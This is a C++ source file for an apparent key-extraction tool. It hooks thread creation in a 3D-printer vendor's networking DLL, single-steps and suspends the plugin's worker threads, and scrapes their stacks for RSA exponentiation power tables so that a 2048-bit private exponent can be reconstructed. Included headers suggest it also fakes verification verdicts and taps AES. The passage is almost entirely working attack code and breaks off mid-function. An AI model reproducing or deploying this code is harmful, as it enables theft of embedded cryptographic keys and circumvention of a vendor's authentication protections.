#include "expshare.hpp"
#include "host/verdict_flip.hpp"
#include "host/aes_tap.hpp"
#include "output.h"
#include "reconstruct.h"
#include "bigint.h"

#include <winsock2.h>
#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include "MinHook.h"
#include "shim/verify_fake.hpp"
#include "host/cpu_probe.hpp"

#include <algorithm>
#include <array>
#include <atomic>
#include <chrono>
#include <cstdio>
#include <cstring>
#include <string>
#include <thread>
#include <unordered_map>
#include <unordered_set>
#include <mutex>
#include <vector>

#include <openssl/bio.h>
#include <openssl/evp.h>
#include <openssl/pem.h>
#include <openssl/x509.h>
#include <openssl/bn.h>

namespace bbl {
namespace {

struct StackRange {
    uint64_t lo = 0;
    uint64_t hi = 0;
    size_t size = 0;
};

struct SnapStep {
    uint64_t start = 0;
    uint64_t got = 0;
    std::vector<uint8_t> data;
};

struct ThreadStack {
    DWORD tid = 0;
    uint64_t rsp = 0;
    uint64_t rip = 0;
    StackRange stack;
    bool ok = false;
    uint64_t snap_start = 0;
    uint64_t snap_got = 0;
    std::vector<uint8_t> snap;
    std::vector<SnapStep> snap_steps;
};

static bool safe_copy(void* dst, const void* src, size_t n) {
    __try {
        std::memcpy(dst, src, n);
        return true;
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        return false;
    }
}

struct HookJob { HANDLE h; DWORD tid; };
using CreateThreadFn = HANDLE (WINAPI *)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE,
                                         LPVOID, DWORD, LPDWORD);
static std::atomic<bool> g_hook_enabled{false};
static thread_local bool g_in_hook_creation = false;
static FILE* g_hook_file = nullptr;
static std::mutex g_hook_mu;

constexpr size_t kHookSnapMax = 0x240;
struct HookMemRec {
    uint32_t tid = 0;
    uint64_t hi = 0;
    uint64_t start = 0;
    uint32_t got = 0;
    std::array<uint8_t, kHookSnapMax> data{};
};
static std::mutex g_hookmem_mu;
static std::vector<HookMemRec> g_hookmem;
static std::atomic<size_t> g_hookmem_count{0};
static std::atomic<bool> g_hookmem_enabled{false};
static std::atomic<int> g_steppers_started{0};
static std::atomic<int> g_steppers_active{0};
static std::atomic<bool> g_stepper_abort{false};
static std::atomic<long long> g_step_slices{0};
static std::atomic<long long> g_step_getfail{0};
static std::atomic<long long> g_step_setok{0};
static std::atomic<long long> g_step_setfail{0};
// Stepper per-sample window (microseconds) chosen from a CPU-speed probe at
// hook-install time; 0 until set. BBL_HOOK_STEP_US overrides it.
static std::atomic<int> g_auto_step_us{0};
// Window the steppers actually ran at this capture, for load-test readback.
static std::atomic<int> g_used_step_us{0};
// Load-test signal: how many squarings separated each pair of consecutive
// recorded accumulator snapshots during reconstruction, as a histogram indexed
// by squaring count. The window is correct when this stays well under the
// bridging cap on every machine.
static std::atomic<long> g_khist[64];
static CreateThreadFn g_orig_ct = nullptr;
using NtCreateThreadExFn = NTSTATUS (NTAPI *)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
                                             ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
static NtCreateThreadExFn g_orig_ntct = nullptr;

static void publish_hook_records(const std::vector<HookMemRec>& recs) {
    if (recs.empty()) return;
    if (g_hookmem_enabled.load(std::memory_order_relaxed)) {
        std::lock_guard<std::mutex> lk(g_hookmem_mu);
        if (g_hookmem.capacity() < g_hookmem.size() + recs.size())
            g_hookmem.reserve(g_hookmem.size() + recs.size() + 1024);
        for (const auto& r : recs) g_hookmem.push_back(r);
        g_hookmem_count.store(g_hookmem.size(), std::memory_order_relaxed);
        return;
    }
    std::lock_guard<std::mutex> lk(g_hook_mu);
    if (!g_hook_file) return;
    for (const auto& r : recs) {
        std::fwrite(&r.tid, 1, 4, g_hook_file);
        std::fwrite(&r.hi, 1, 8, g_hook_file);
        std::fwrite(&r.start, 1, 8, g_hook_file);
        std::fwrite(&r.got, 1, 4, g_hook_file);
        if (r.got) std::fwrite(r.data.data(), 1, r.got, g_hook_file);
    }
    std::fflush(g_hook_file);
}

static DWORD WINAPI hook_stepper_entry(LPVOID param) {
    HookJob* job = reinterpret_cast<HookJob*>(param);
    HANDLE h = job->h;
    DWORD tid = job->tid;
    delete job;
    const bool prod = g_hookmem_enabled.load(std::memory_order_relaxed);
    int steps = prod ? 100000 : 2000;
    if (const char* e = std::getenv("BBL_HOOK_STEPS")) { int v = std::atoi(e); if (v > 0) steps = v; }
    // Window: explicit BBL_HOOK_STEP_US wins; otherwise the auto value picked
    // from the CPU-speed probe at hook install (prod capture); 30 for selftest.
    int delay_us;
    if (const char* e = std::getenv("BBL_HOOK_STEP_US")) {
        int v = std::atoi(e);
        delay_us = (v >= 0) ? v : (prod ? g_auto_step_us.load(std::memory_order_relaxed) : 30);
    } else {
        delay_us = prod ? g_auto_step_us.load(std::memory_order_relaxed) : 30;
    }
    if (delay_us <= 0) delay_us = prod ? 16 : 30;
    { int ex = 0; g_used_step_us.compare_exchange_strong(ex, delay_us); }
    LARGE_INTEGER freq{}, t0{}, tn{};
    QueryPerformanceFrequency(&freq);
    LONGLONG ticks = (LONGLONG)((double)freq.QuadPart * (double)delay_us / 1000000.0);
    // Nothing between SuspendThread and ResumeThread may allocate or take a
    // heap lock: the suspended worker itself can hold the process heap lock.
    // Build snapshots in a pre-reserved per-stepper buffer and publish them
    // only after the worker has been resumed (or has exited).
    std::vector<uint8_t> data(kHookSnapMax, 0);
    std::vector<uint8_t> prev(kHookSnapMax, 0);
    std::vector<HookMemRec> local_recs;
    local_recs.reserve(16384);
    size_t prev_len = 0;
    bool have_prev = false;
    long slices = 0, getfail = 0, setok = 0, setfail = 0, rec_count = 0;

    DWORD first = ResumeThread(h);
    if (first == (DWORD)-1 || first == 0) {
        ResumeThread(h);
        g_step_getfail.fetch_add(1, std::memory_order_relaxed);
        std::fprintf(stderr, "[stepper tid=%lu] worker not suspended at start\n", (unsigned long)tid);
        bbl::flip_release_worker(tid);
        g_steppers_active.fetch_sub(1);
        return 0;
    }

    for (int si = 0; si < steps; ++si) {
        if (g_stepper_abort.load(std::memory_order_relaxed)) break;
        // Rare fallback: reserve more capacity while the worker is running.
        if (local_recs.size() >= local_recs.capacity())
            local_recs.reserve(local_recs.capacity() ? local_recs.capacity() * 2 : 4096);
        QueryPerformanceCounter(&t0);
        while (true) {
            QueryPerformanceCounter(&tn);
            if (tn.QuadPart - t0.QuadPart >= ticks) break;
            YieldProcessor();
        }
        DWORD suspOld = SuspendThread(h);
        ++slices;

        bool changed = false;
        uint64_t snap_hi = 0, snap_start = 0;
        uint32_t snap_len = 0;

        if (suspOld != (DWORD)-1) {
            CONTEXT c{};
            c.ContextFlags = CONTEXT_CONTROL | CONTEXT_DEBUG_REGISTERS;
            if (GetThreadContext(h, &c) && c.Rsp) {
                bbl::flip_program_context(&c);
                c.ContextFlags = CONTEXT_DEBUG_REGISTERS;
                if (SetThreadContext(h, &c)) ++setok; else ++setfail;
                c.ContextFlags = CONTEXT_CONTROL;
                MEMORY_BASIC_INFORMATION mbi{};
                if (VirtualQuery((LPCVOID)(uintptr_t)c.Rsp, &mbi, sizeof mbi)) {
                    uint64_t hi = (uint64_t)(uintptr_t)mbi.BaseAddress + (uint64_t)mbi.RegionSize;
                    uint64_t sa = c.Rsp + 0x10d0;
                    if (hi > sa) {
                        size_t want = std::min<uint64_t>(kHookSnapMax, hi - sa);
                        size_t off = 0;
                        while (off < want) {
                            size_t chunk = std::min<size_t>(4096 - (size_t)((sa + off) & 4095), want - off);
                            if (!safe_copy(data.data() + off, (const void*)(uintptr_t)(sa + off), chunk)) break;
                            off += chunk;
                        }
                        if (off >= 0x100) {
                            if (!have_prev || off != prev_len ||
                                std::memcmp(data.data(), prev.data(), off) != 0) {
                                std::memcpy(prev.data(), data.data(), off);
                                prev_len = off;
                                have_prev = true;
                                changed = true;
                                snap_hi = hi; snap_start = sa;
                                snap_len = (uint32_t)off;
                            }
                        }
                    }
                }
            } else {
                ++getfail;
            }
        }

        if (changed) {
            // local_recs has spare capacity, so this copies the inline record
            // without a heap allocation while the worker is suspended.
            HookMemRec r{};
            r.tid = tid; r.hi = snap_hi; r.start = snap_start; r.got = snap_len;
            std::memcpy(r.data.data(), prev.data(), snap_len);
            local_recs.push_back(r);
            ++rec_count;
        }

        if (suspOld != (DWORD)-1) ResumeThread(h);

        DWORD code = 0;
        if (GetExitCodeThread(h, &code) && code != STILL_ACTIVE) break;
    }
    ResumeThread(h);
    publish_hook_records(local_recs);
    g_step_slices.fetch_add(slices, std::memory_order_relaxed);
    g_step_getfail.fetch_add(getfail, std::memory_order_relaxed);
    g_step_setok.fetch_add(setok, std::memory_order_relaxed);
    g_step_setfail.fetch_add(setfail, std::memory_order_relaxed);
    std::fprintf(stderr, "[stepper tid=%lu slices=%ld getfail=%ld setok=%ld setfail=%ld recs=%ld abort=%d]\n",
                 (unsigned long)tid, slices, getfail, setok, setfail, rec_count,
                 (int)g_stepper_abort.load(std::memory_order_relaxed));
    bbl::flip_release_worker(tid);
    g_steppers_active.fetch_sub(1);
    return 0;
}

static HANDLE WINAPI hk_CreateThread(LPSECURITY_ATTRIBUTES sa, SIZE_T st, LPTHREAD_START_ROUTINE start,
                                     LPVOID param, DWORD flags, LPDWORD tidOut) {
    HMODULE pm = GetModuleHandleA("bambu_networking.dll");
    HMODULE smh = nullptr;
    bool plugin_start = false;
    if (pm && start) {
        if (GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                               GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                               (LPCSTR)start, &smh) && smh == pm) plugin_start = true;
    }
    if (g_hook_enabled.load(std::memory_order_relaxed) && !g_in_hook_creation) {
        DWORD tid = 0;
        HANDLE h = g_orig_ct(sa, st, start, param, flags | CREATE_SUSPENDED, &tid);
        if (h) {
            HookJob* job = new HookJob{h, tid};
            g_in_hook_creation = true;
            HANDLE stepper = g_orig_ct(nullptr, 0, hook_stepper_entry, job, 0, nullptr);
            g_in_hook_creation = false;
            if (!stepper) { ResumeThread(h); delete job; }
            if (tidOut) *tidOut = tid;
            return h;
        }
    }
    return g_orig_ct(sa, st, start, param, flags, tidOut);
}

static NTSTATUS NTAPI hk_NtCreateThreadEx(PHANDLE ph, ACCESS_MASK da, PVOID oa, HANDLE proc,
                                         PVOID start, PVOID arg, ULONG flags, SIZE_T zb,
                                         SIZE_T ss, SIZE_T mss, PVOID attr) {
    HMODULE pm = GetModuleHandleA("bambu_networking.dll");
    HMODULE smh = nullptr;
    bool plugin_start = false;
    if (pm && start) {
        if (GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                               GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                               (LPCSTR)start, &smh) && smh == pm) plugin_start = true;
    }
    if (g_hook_enabled.load(std::memory_order_relaxed) && !g_in_hook_creation) {
        NTSTATUS st = g_orig_ntct(ph, da, oa, proc, start, arg, flags | 1u, zb, ss, mss, attr);
        if (st >= 0 && ph && *ph) {
            DWORD tid = 0;
            HMODULE k32 = GetModuleHandleA("kernel32.dll");
            auto get_tid = k32 ? (DWORD (WINAPI *)(HANDLE))GetProcAddress(k32, "GetThreadId") : nullptr;
            if (get_tid) tid = get_tid(*ph);
            HookJob* job = new HookJob{*ph, tid};
            g_in_hook_creation = true;
            HANDLE stepper = nullptr;
            if (g_orig_ct) stepper = g_orig_ct(nullptr, 0, hook_stepper_entry, job, 0, nullptr);
            else stepper = CreateThread(nullptr, 0, hook_stepper_entry, job, 0, nullptr);
            g_in_hook_creation = false;
            if (!stepper) { ResumeThread(*ph); delete job; }
        }
        return st;
    }
    return g_orig_ntct(ph, da, oa, proc, start, arg, flags, zb, ss, mss, attr);
}

static void plugin_thread_cb(void* hptr, unsigned long tid) {
    HANDLE h = (HANDLE)hptr;
    if (tid) bbl::flip_hold_worker(tid);
    HookJob* job = new HookJob{h, (DWORD)tid};
    g_steppers_started.fetch_add(1);
    g_steppers_active.fetch_add(1);
    HANDLE stepper = CreateThread(nullptr, 0, hook_stepper_entry, job, 0, nullptr);
    if (!stepper) { g_steppers_active.fetch_sub(1); ResumeThread(h); delete job; }
}

static bool install_thread_hook_mem(int max_hold) {
    if (g_hook_enabled.load(std::memory_order_relaxed)) return true;
    {
        std::lock_guard<std::mutex> lk(g_hookmem_mu);
        g_hookmem.clear();
        g_hookmem_count.store(0, std::memory_order_relaxed);
    }
    g_steppers_started.store(0);
    g_steppers_active.store(0);
    g_stepper_abort.store(false);
    if (!bbl::install_thread_creation_hook()) {
        std::fprintf(stderr, "[exp-capture] thread creation hook install failed\n");
        g_hookmem_enabled.store(false, std::memory_order_relaxed);
        return false;
    }
    g_hookmem_enabled.store(true, std::memory_order_relaxed);
    // Pick the stepper sampling window from a one-shot CPU-speed probe (unless
    // BBL_HOOK_STEP_US forces it), done here so it never suspends a held worker.
    if (std::getenv("BBL_HOOK_STEP_US")) {
        g_auto_step_us.store(0, std::memory_order_relaxed);
    } else {
        int aus = bbl::auto_step_us();
        g_auto_step_us.store(aus, std::memory_order_relaxed);
        std::fprintf(stderr, "[exp-capture] auto stepper window=%dus (CPU-speed probe)\n", aus);
    }
    bbl::set_plugin_thread_max_hold(max_hold);
    bbl::set_plugin_thread_created_callback(&plugin_thread_cb);
    bbl::set_plugin_thread_suspend_hook(true);
    g_hook_enabled.store(true, std::memory_order_relaxed);
    std::fprintf(stderr, "[exp-capture] plugin thread hook armed (max_hold=%d)\n", max_hold);
    return true;
}

static void stop_thread_hook_mem() {
    bbl::set_plugin_thread_suspend_hook(false);
    bbl::set_plugin_thread_created_callback(nullptr);
    g_hook_enabled.store(false, std::memory_order_relaxed);
    g_hookmem_enabled.store(false, std::memory_order_relaxed);
}

static void install_thread_hook() {
    if (g_hook_enabled.load(std::memory_order_relaxed)) return;
    std::string hp;
    if (const char* dp = std::getenv("BBL_EXP_DUMP")) if (dp[0]) hp = std::string(dp) + "_hook.bin";
    if (hp.empty()) return;
    g_hook_file = std::fopen(hp.c_str(), "wb");
    if (!g_hook_file) return;
    bbl::set_plugin_thread_created_callback(&plugin_thread_cb);
    bbl::set_plugin_thread_suspend_hook(true);
    g_hook_enabled.store(true, std::memory_order_relaxed);
    std::fprintf(stderr, "[exp-probe] plugin thread hook callback registered -> %s\n", hp.c_str());
}

static void sleep_us_precise(long us) {
    LARGE_INTEGER freq{}, start{}, now{};
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start);
    LONGLONG ticks = (LONGLONG)((double)freq.QuadPart * (double)us / 1000000.0);
    do {
        QueryPerformanceCounter(&now);
        if (now.QuadPart - start.QuadPart >= ticks) break;
        YieldProcessor();
    } while (true);
}

static std::vector<ThreadStack> enumerate_thread_stacks(const std::unordered_set<uint32_t>* known = nullptr) {
    std::vector<ThreadStack> out;
    DWORD pid = GetCurrentProcessId();
    DWORD selftid = GetCurrentThreadId();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return out;
    std::vector<DWORD> tids;
    THREADENTRY32 te{};
    te.dwSize = sizeof(te);
    for (BOOL ok = Thread32First(snap, &te); ok; ok = Thread32Next(snap, &te)) {
        if (te.th32OwnerProcessID != pid) continue;
        tids.push_back(te.th32ThreadID);
    }
    CloseHandle(snap);
    for (size_t ti = tids.size(); ti > 0; --ti) {
        DWORD tid = tids[ti - 1];
        ThreadStack ts;
        ts.tid = tid;
        HANDLE h = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT |
                              THREAD_QUERY_INFORMATION, FALSE, tid);
        if (!h) { out.push_back(ts); continue; }
        if (tid != selftid) SuspendThread(h);
        CONTEXT ctx{};
        ctx.ContextFlags = CONTEXT_CONTROL;
        if (GetThreadContext(h, &ctx)) {
            ts.rsp = ctx.Rsp;
            ts.rip = ctx.Rip;
            MEMORY_BASIC_INFORMATION mbi{};
            if (ts.rsp && VirtualQuery((LPCVOID)(uintptr_t)ts.rsp, &mbi, sizeof mbi)) {
                ts.stack.lo = (uint64_t)(uintptr_t)mbi.BaseAddress;
                ts.stack.size = mbi.RegionSize;
                ts.stack.hi = ts.stack.lo + ts.stack.size;
                ts.ok = (mbi.State == MEM_COMMIT);
            }
            const char* ns = std::getenv("BBL_NARROW");
            bool is_new = known && known->find(tid) == known->end();
            if (ns && ns[0] == '1' && is_new && ts.rsp && ts.stack.hi > ts.rsp + 0x100) {
                uint64_t sa = ts.rsp > 0x100 ? ts.rsp - 0x100 : ts.rsp;
                size_t want = std::min<uint64_t>(0x2000, ts.stack.hi - sa);
                ts.snap_start = sa;
                ts.snap.assign(want, 0);
                size_t off = 0;
                while (off < want) {
                    size_t chunk = std::min<size_t>(4096 - (size_t)((sa + off) & 4095), want - off);
                    if (!safe_copy(ts.snap.data() + off, (const void*)(uintptr_t)(sa + off), chunk)) break;
                    off += chunk;
                }
                ts.snap_got = off;
                if (off < 0x100) ts.snap.clear();
            }
        }
        if (tid != selftid && known && known->find(tid) == known->end()) {
            const char* st = std::getenv("BBL_STEPS");
            int steps = st && st[0] ? std::atoi(st) : 0;
            if (steps > 0 && std::getenv("BBL_NARROW") && std::getenv("BBL_NARROW")[0] == '1') {
                int step_us = 30;
                if (const char* su = std::getenv("BBL_STEP_US")) { int v = std::atoi(su); if (v >= 0) step_us = v; }
                LARGE_INTEGER freq{}, t0{}, tn{};
                QueryPerformanceFrequency(&freq);
                LONGLONG step_ticks = (LONGLONG)((double)freq.QuadPart * (double)step_us / 1000000.0);
                for (int si = 0; si < steps; ++si) {
                    ResumeThread(h);
                    QueryPerformanceCounter(&t0);
                    while (step_ticks > 0) {
                        QueryPerformanceCounter(&tn);
                        if (tn.QuadPart - t0.QuadPart >= step_ticks) break;
                        YieldProcessor();
                    }
                    SuspendThread(h);
                    CONTEXT c2{};
                    c2.ContextFlags = CONTEXT_CONTROL;
                    if (GetThreadContext(h, &c2) && c2.Rsp) {
                        MEMORY_BASIC_INFORMATION m2{};
                        if (VirtualQuery((LPCVOID)(uintptr_t)c2.Rsp, &m2, sizeof m2)) {
                            uint64_t hi2 = (uint64_t)(uintptr_t)m2.BaseAddress + m2.RegionSize;
                            uint64_t sa2 = c2.Rsp > 0x100 ? c2.Rsp - 0x100 : c2.Rsp;
                            if (hi2 > sa2) {
                                size_t want2 = std::min<uint64_t>(0x2000, hi2 - sa2);
                                SnapStep ss; ss.start = sa2; ss.data.assign(want2, 0);
                                size_t off2 = 0;
                                while (off2 < want2) {
                                    size_t chunk = std::min<size_t>(4096 - (size_t)((sa2 + off2) & 4095), want2 - off2);
                                    if (!safe_copy(ss.data.data() + off2, (const void*)(uintptr_t)(sa2 + off2), chunk)) break;
                                    off2 += chunk;
                                }
                                ss.got = off2;
                                if (off2 >= 0x100) ts.snap_steps.push_back(std::move(ss));
                            }
                        }
                    }
                }
            }
        }
        if (tid != selftid) ResumeThread(h);
        CloseHandle(h);
        out.push_back(ts);
    }
    return out;
}

static BIGNUM* modulus_from_app_cert_pem(const std::string& pem) {
    if (pem.empty()) return nullptr;
    BIO* bio = BIO_new_mem_buf(pem.data(), (int)pem.size());
    if (!bio) return nullptr;
    X509* cert = PEM_read_bio_X509(bio, nullptr, nullptr, nullptr);
    BIO_free(bio);
    if (!cert) return nullptr;
    EVP_PKEY* pk = X509_get_pubkey(cert);
    X509_free(cert);
    if (!pk) return nullptr;
    BIGNUM* n = nullptr;
    if (EVP_PKEY_get_bn_param(pk, "n", &n) != 1) n = nullptr;
    EVP_PKEY_free(pk);
    if (!n || BN_num_bits(n) != 2048) { if (n) BN_free(n); return nullptr; }
    return n;
}

static BIGNUM* bn_from_le256(const uint8_t* p) { return BN_lebin2bn(p, 256, nullptr); }

static bool is_zero_256(const uint8_t* p) {
    for (int i = 0; i < 256; ++i) if (p[i]) return false;
    return true;
}
static bool is_one_256(const uint8_t* p) {
    if (p[0] != 1) return false;
    for (int i = 1; i < 256; ++i) if (p[i]) return false;
    return true;
}

// Scan one stack snapshot for a 16-entry power table: 16 consecutive 256-byte
// little-endian integers, one of which is exactly 1, and all entries < N (when
// N is supplied). Returns offsets relative to stack.hi.
static std::vector<std::pair<int64_t, bool>>
find_power_tables_in_buf(const uint8_t* buf, size_t n, uint64_t hi, const BIGNUM* N) {
    std::vector<std::pair<int64_t, bool>> hits;
    const size_t TBL = 16 * 256;
    if (n < TBL) return hits;
    for (size_t off = 0; off + TBL <= n; off += 4) {
        bool has_one = false, bad = false;
        for (int i = 0; i < 16; ++i) {
            const uint8_t* p = buf + off + i * 256;
            if (is_zero_256(p)) { bad = true; break; }
            if (is_one_256(p)) has_one = true;
        }
        if (bad || !has_one) continue;
        bool mod_ok = true;
        if (N) {
            for (int i = 0; i < 16; ++i) {
                BIGNUM* e = bn_from_le256(buf + off + i * 256);
                if (!e || BN_is_zero(e) || BN_cmp(e, N) >= 0) { mod_ok = false; if (e) BN_free(e); break; }
                BN_free(e);
            }
        }
        if (mod_ok) hits.push_back({(int64_t)off - (int64_t)n, true});
    }
    return hits;
}

static bool find_table_base(const std::vector<BIGNUM*>& entries, const BIGNUM* N,
                            BN_CTX* ctx, BIGNUM** out_base) {
    *out_base = nullptr;
    for (size_t i = 0; i < entries.size(); ++i) {
        const BIGNUM* e = entries[i];
        if (!e || BN_is_zero(e) || BN_is_one(e)) continue;
        if (BN_cmp(e, N) >= 0) continue;
        std::vector<BIGNUM*> pw(16, nullptr);
        pw[0] = BN_new(); if (!pw[0]) continue; BN_one(pw[0]);
        bool ok = true;
        for (int k = 1; k < 16; ++k) {
            pw[k] = BN_new();
            if (!pw[k] || !BN_mod_mul(pw[k], pw[k - 1], e, N, ctx)) { ok = false; break; }
        }
        if (ok) {
            std::vector<bool> used(entries.size(), false);
            bool all = true;
            for (int k = 0; k < 16; ++k) {
                bool hit = false;
                for (size_t j = 0; j < entries.size(); ++j) {
                    if (!used[j] && entries[j] && BN_cmp(pw[k], entries[j]) == 0) {
                        used[j] = true; hit = true; break;
                    }
                }
                if (!hit) { all = false; break; }
            }
            for (BIGNUM* b : pw) if (b) BN_free(b);
            if (all) { *out_base = BN_dup(e); return *out_base != nullptr; }
        } else {
            for (BIGNUM* b : pw) if (b) BN_free(b);
        }
    }
    return false;
}

static int64_t find_valid_power_table(const uint8_t* buf, size_t n, uint64_t hi,
                                      const BIGNUM* N, int64_t* out_rel) {
    if (!N) return -1;
    BN_CTX* ctx = BN_CTX_new();
    const size_t TBL = 16 * 256;
    int64_t rel = -1;
    for (size_t off = 0; off + TBL <= n; off += 4) {
        bool has_one = false;
        std::vector<BIGNUM*> ent;
        bool ok = true;
        for (int i = 0; i < 16; ++i) {
            const uint8_t* p = buf + off + i * 256;
            if (is_zero_256(p)) { ok = false; break; }
            if (is_one_256(p)) has_one = true;
            BIGNUM* e = bn_from_le256(p);
            if (!e || BN_is_zero(e) || BN_cmp(e, N) >= 0) { ok = false; if (e) BN_free(e); break; }
            ent.push_back(e);
        }
        if (ok && has_one) {
            BIGNUM* base = nullptr;
            if (find_table_base(ent, N, ctx, &base)) { BN_free(base); rel = (int64_t)off - (int64_t)n; }
        }
        for (BIGNUM* e : ent) BN_free(e);
        if (rel >= 0) break;
    }
    BN_CTX_free(ctx);
    if (out_rel) *out_rel = rel;
    return rel;
}

// Scan a stack snapshot for the 10-slot descriptor table layout (10 slots,
// stride 0x120, lo@+0x10, hi@+0x14, bigint@+0x18, count@+0x118).
static std::vector<int64_t> find_desc_table(const uint8_t* buf, size_t n, uint64_t hi) {
    std::vector<int64_t> hits;
    const size_t stride = 0x120, need = stride * 10;
    if (n < need) return hits;
    auto rd32 = [](const uint8_t* p) { uint32_t v; std::memcpy(&v, p, 4); return v; };
    for (size_t off = 0; off + need <= n; off += 4) {
        bool all = true;
        for (int j = 0; j < 10; ++j) {
            const uint8_t* b = buf + off + j * stride;
            uint32_t lo = rd32(b + 0x10), hi_ = rd32(b + 0x14), cnt = rd32(b + 0x118);
            if (lo >= 10 || (hi_ != 128 && hi_ != 512) || cnt != 1) { all = false; break; }
            if (is_zero_256(b + 0x18)) { all = false; break; }
        }
        if (all) hits.push_back((int64_t)off - (int64_t)n);
    }
    return hits;
}

static bool validate_table_at(const uint8_t* buf, size_t start, size_t n,
                              const BIGNUM* N, BN_CTX* ctx) {
    const size_t TBL = 16 * 256;
    if (start + TBL > n) return false;
    std::vector<BIGNUM*> ent;
    bool has_one = false;
    for (int i = 0; i < 16; ++i) {
        const uint8_t* p = buf + start + i * 256;
        if (is_zero_256(p)) { for (BIGNUM* e : ent) BN_free(e); return false; }
        if (is_one_256(p)) has_one = true;
        BIGNUM* e = bn_from_le256(p);
        if (!e || BN_is_zero(e) || BN_cmp(e, N) >= 0) { if (e) BN_free(e); for (BIGNUM* x : ent) BN_free(x); return false; }
        ent.push_back(e);
    }
    BIGNUM* base = nullptr;
    bool ok = has_one && find_table_base(ent, N, ctx, &base);
    if (base) BN_free(base);
    for (BIGNUM* e : ent) BN_free(e);
    return ok;
}

static BIGNUM* parse_table_base(const uint8_t* buf, size_t n, int64_t rel,
                                const BIGNUM* N, BN_CTX* ctx) {
    int64_t st64 = (int64_t)n + rel;
    if (st64 < 0 || st64 + 16 * 256 > (int64_t)n) return nullptr;
    size_t st = (size_t)st64;
    std::vector<BIGNUM*> ent;
    for (int i = 0; i < 16; ++i) {
        BIGNUM* e = bn_from_le256(buf + st + (size_t)i * 256);
        if (!e || BN_is_zero(e) || BN_cmp(e, N) >= 0) { if (e) BN_free(e); for (BIGNUM* x : ent) BN_free(x); return nullptr; }
        ent.push_back(e);
    }
    BIGNUM* base = nullptr;
    bool ok = find_table_base(ent, N, ctx, &base);
    for (BIGNUM* e : ent) BN_free(e);
    if (!ok) { if (base) BN_free(base); return nullptr; }
    return base;
}

static bool read_stack_top(uint64_t hi, size_t max_bytes, std::vector<uint8_t>& out) {
    size_t pages = max_bytes / 4096;
    std::vector<std::array<uint8_t,4096>> chunks;
    chunks.reserve(pages);
    for (size_t k = 1; k <= pages; ++k) {
        uint64_t addr = hi - k * 4096;
        if (addr < 4096) break;
        MEMORY_BASIC_INFORMATION mbi{};
        if (!VirtualQuery((LPCVOID)(uintptr_t)addr, &mbi, sizeof mbi)) break;
        if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) ||
            !(mbi.Protect & (PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY |
                             PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE))) break;
        std::array<uint8_t,4096> c{};
        if (!safe_copy(c.data(), (const void*)(uintptr_t)addr, 4096)) break;
        chunks.push_back(c);
    }
    if (chunks.empty()) { out.clear(); return false; }
    out.assign(chunks.size() * 4096, 0);
    for (size_t i = 0; i < chunks.size(); ++i) {
        size_t srcidx = chunks.size() - 1 - i;
        std::memcpy(out.data() + i * 4096, chunks[srcidx].data(), 4096);
    }
    return true;
}

} // namespace

void probe_thread_stacks(const std::string& app_cert_pem,
                         const std::function<void()>& trigger, int seconds) {
    BIGNUM* N = modulus_from_app_cert_pem(app_cert_pem);
    BN_CTX* bnctx = BN_CTX_new();
    std::fprintf(stderr, "[exp-probe] stacks probe: N=%s bits=%d\n",
                 N ? "ok" : "missing", N ? BN_num_bits(N) : 0);

    std::atomic<bool> stop{false};
    std::atomic<bool> trig_paused{false};
    std::thread trig([&]() {
        while (!stop.load(std::memory_order_relaxed)) {
            if (trig_paused.load(std::memory_order_relaxed)) {
                std::this_thread::sleep_for(std::chrono::milliseconds(2));
                continue;
            }
            if (trigger) trigger();
            int tms = 40;
            if (const char* tm = std::getenv("BBL_TRIGGER_MS")) { int v = std::atoi(tm); if (v >= 1) tms = v; }
            std::this_thread::sleep_for(std::chrono::milliseconds(tms));
        }
    });
    std::this_thread::sleep_for(std::chrono::milliseconds(500));

    struct StackInfo { uint64_t lo=0, hi=0; size_t size=0; };
    auto list_stacks = [&]() {
        std::vector<StackInfo> out;
        auto ts = enumerate_thread_stacks();
        for (const auto& t : ts) {
            if (!t.ok || t.stack.size < 4096) continue;
            bool dup = false;
            for (auto& c : out) if (c.hi == t.stack.hi) { dup = true; break; }
            if (!dup) out.push_back({t.stack.lo, t.stack.hi, t.stack.size});
        }
        return out;
    };
    auto stacks = list_stacks();
    std::fprintf(stderr, "[exp-probe] stack cands=%zu\n", stacks.size());

    const size_t MAX_TOP = 0x5000;
    auto find_table_in = [&](const std::vector<uint8_t>& buf, int64_t* rel_out, BN_CTX* ctx) -> bool {
        size_t n = buf.size();
        for (size_t off = 0; off + 256 <= n; off += 4) {
            if (!is_one_256(buf.data() + off)) continue;
            for (int k = 0; k < 16; ++k) {
                if ((size_t)k * 256 > off) break;
                size_t st = off - (size_t)k * 256;
                if (!N || !ctx || !validate_table_at(buf.data(), st, n, N, ctx)) continue;
                *rel_out = (int64_t)st - (int64_t)n;
                return true;
            }
        }
        return false;
    };

    // Phase 1: locate the caller stack holding a power table.
    uint64_t caller_hi = 0;
    std::vector<uint8_t> caller_snap;
    int64_t caller_tbl_rel = 0;
    {
        auto t0 = std::chrono::steady_clock::now();
        while (std::chrono::duration_cast<std::chrono::milliseconds>(
                   std::chrono::steady_clock::now() - t0).count() < 2500 && !caller_hi) {
            for (const auto& st : stacks) {
                std::vector<uint8_t> buf;
                if (!read_stack_top(st.hi, MAX_TOP, buf)) continue;
                int64_t rel = 0;
                if (find_table_in(buf, &rel, bnctx)) {
                    caller_hi = st.hi; caller_tbl_rel = rel; caller_snap = buf;
                    std::fprintf(stderr, "[exp-probe] caller stack hi=0x%llx size=%zu tbl_rel=%lld\n",
                                 (unsigned long long)st.hi, buf.size(), (long long)rel);
                    break;
                }
            }
        }
